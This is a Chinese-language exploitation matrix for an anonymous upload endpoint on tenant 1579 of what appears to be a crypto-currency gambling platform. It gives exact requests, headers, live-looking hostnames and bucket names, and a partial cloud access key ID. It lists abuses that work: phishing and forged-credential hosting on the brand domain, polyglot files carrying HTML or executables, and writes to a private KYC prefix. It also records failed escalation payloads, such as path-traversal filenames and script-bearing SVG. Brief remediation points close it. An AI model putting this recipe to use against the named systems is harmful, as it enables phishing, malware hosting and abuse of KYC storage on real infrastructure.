# 1579 租户 backstage 上传实际利用矩阵（2026-11-13 实测）

## 入口
POST https://65ku0-876k0-tyk0-kfw3.sdwucfuofhetgfytnhdjs.com/hall/api/backstage/upload
头：siteCode:1579 / currency:USDT / x-version:9 / Upload-Business-Id:claim|publicityPlaza|KYC_HIP / Image-Validation-Mode:loose
multipart 字段：uploadfile（唯一有效名）
零 Cookie / 零 token / 零 UserId → 200 code=1。

## 落点与可读性
- claim → https://cfwyba-1579-ppp.oss-accelerate.aliyuncs.com/claim/upload/<visitorUid>_<YYYYMMDDHHmmss.SSS>.<ext>，匿名 GET 200，public-read。
- 同一对象在 AWS S3 2bpdht-1579-ppp.s3.ap-east-1.amazonaws.com 同 key 匿名 GET 200（双写，均 public-read）。
- **12478 ALB（roqu583041-1998625880.ap-southeast-1.elb.amazonaws.com:12478，本任务门户）就是该租户 oss_domain/lobby_domain，直接反代同一 OSS 桶**：/claim/upload/... 与 /home/register 同 host 同源 200。567u333.com、www.5671060.cc 同路径 200。
- visitorUid 服务端固定（本例 163509563），多次上传复用 → 可把匿名上传归并成同一访客。

## 实际可达成的利用
1. 匿名把图片/二进制托管到官方品牌域 + 门户同源域（钓鱼素材、伪造凭证、投放）。
2. mp4/webm 只校验 ftyp 魔数 → ftyp+任意字节（含 HTML/PE）原样落盘（video/mp4，≤约16MB/次）。
3. .ico 接受：回落 Content-Type: image/x-icon + Content-Disposition: attachment + x-oss-force-download: true；.png 无 force-download（inline）。
4. KYC_HIP → 200 data.url={$WG_BUCKET_SITE$}/siteadmin/private/kyc/hip/<32hex>.png?x-oss-credential=LTAI5tEs…%2F<date>%2Fcn-hongkong%2Foss%2Faliyun_v4_request&x-oss-expires=3600&x-oss-signature=…
   把占位符替换为 cfwyba-1579-ppp.oss-accelerate.aliyuncs.com、参数原样保留 → GET 200（私密前缀匿名写入 + 1 小时内凭签名读回）；裸路径 403。回显泄露平台 RAM AK ID 与 region。

## 实测封死的升级面（别再重复）
- .svgz（gzip/明文 SVG 含 script）→ 416 4112416 / 403 forbidden；.svg → 403。
- HTML 体改 .png / filename=x.html → 416 4112416。
- ?response-content-type=text/html、?response-content-disposition=inline → OSS 与 12478 ALB 均 400 Bad Request（匿名不能覆盖响应头）。
- filename=a.png/../../index.html → 416（对象名服务端生成，路径不可控）。
- Upload-Business-Id: claim/../../siteadmin → 402 4112402（业务分区白名单）。
- .apk（PK 魔数伪 APK / 合法 zip 结构）→ 416（需真实 APK，未通过）。
- 跨租户同网关 siteCode 1863/1387/1185 → 9111 Failed to obtain server / 41000 currency closed（该网关只承载 1579）。
- S3 桶 ?list-type=2 / ?acl / 根 / KYC 对象裸读 → 403 AccessDenied。
- 连续多次上传后可能转 402 4112402（限速），不是修复。

## 结论
利用上限=官方域匿名图片/二进制公共托管 + 私有 KYC 前缀写入并读回；无存储型 XSS、无代码执行、无会话/他人数据。修复要点：上传接口必须校验会话身份与 siteCode 归属；上传对象默认 private；KYC 禁止匿名写；不要在客户端暴露 AK ID。